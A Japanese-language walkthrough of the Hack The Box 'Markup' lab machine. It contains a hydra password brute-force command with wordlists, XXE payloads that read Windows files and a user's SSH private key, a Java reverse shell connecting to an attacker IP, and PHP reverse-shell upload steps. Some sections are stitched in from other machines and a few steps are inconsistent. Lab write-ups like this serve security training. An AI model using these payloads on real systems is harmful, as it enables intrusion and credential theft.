# Machine - Markup

イントロのマシン


## port scan
#ポート22 #ssh
#ポート80  #httpd 
#ポート443 #HTTPS 

Windowsサーバということも分かった。

```text
└─$ nmap -sV -sC -Pn 10.129.95.225
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-22 07:38 EST
Nmap scan report for 10.129.95.225
Host is up (0.25s latency).
Not shown: 997 filtered ports
PORT    STATE SERVICE  VERSION

22/tcp  open  ssh      OpenSSH for_Windows_8.1 (protocol 2.0)
| ssh-hostkey: 
|   3072 9f:a0:f7:8c:c6:e2:a4:bd:71:87:68:82:3e:5d:b7:9f (RSA)
|   256 90:7d:96:a9:6e:9e:4d:40:94:e7:bb:55:eb:b3:0b:97 (ECDSA)
|_  256 f9:10:eb:76:d4:6d:4f:3e:17:f3:93:d6:0b:8c:4b:81 (ED25519)

80/tcp  open  http     Apache httpd 2.4.41 ((Win64) OpenSSL/1.1.1c PHP/7.2.28)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Win64) OpenSSL/1.1.1c PHP/7.2.28
|_http-title: MegaShopping

443/tcp open  ssl/http Apache httpd 2.4.41 ((Win64) OpenSSL/1.1.1c PHP/7.2.28)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Win64) OpenSSL/1.1.1c PHP/7.2.28
|_http-title: MegaShopping
| ssl-cert: Subject: commonName=localhost
| Not valid before: 2009-11-10T23:48:47
|_Not valid after:  2019-11-08T23:48:47
|_ssl-date: TLS randomness does not represent time
| tls-alpn: 
|_  http/1.1


```

## Enumulation


```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ gobuster dir -u crocodile.htb -w ~/wordlist/common.txt                                     
```

## Access

### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

だめだった。

### ブラウザにログインして、それっぽいID/PWで試し見る

#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試してみると、```admin:password```ということが分かる。

```"/:username=^USER^&password=^PASS^:Wrong Credentials"```
という部分が大切で、```<ドメインを除いたURL Path>:<BurpSuite等でPOSTしているデータを参考にID/Password変数を記載>:NG時のエラー文言> \```という形式だった。
NG時のエラー文言が```assert()```内の文言でもOKだった。このエラー文言の指定が大切で、この文字列と一致しなければ成功と判断していた。

```
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

今回使ったids.txt
```text
admin
guest
user
root
administrator
```

今回使ったpass.txt
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```


### XMLを介して情報を取得

WebサイトのOrderタブから情報をSubmitする際にBurpSuiteをつかって送信データを確認すると、XMLファイルをブラウザからサーバに送信していることがわかる。

このXMLを介して、XML external entity ( #XXE ) injectionというテクニックで情報を取得できる。
https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity#read-file

testというエンティティを宣言する際に、サーバ側にあるファイルを指定することで、
```&test;```でファイルの中身を表示することができる。

```text
<?xml version = "1.0"?>

<!DOCTYPE root [<!ENTITY test SYSTEM 'file:///c:/windows/win.ini'>]>

<order><quantity>10</quantity><item>

&test;

</item><address>222</address></order>
```


```http://10.129.95.192/services.php```のソースコードを見ると、
```Daniel```という人がソースコードを修正していたことが分かった。

```text
<?xml version = "1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///c:/Users/Daniel/.ssh/id_rsa'>]><order><quantity>1</quantity><item>&test;</item><address>111</address></order>
```


る。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。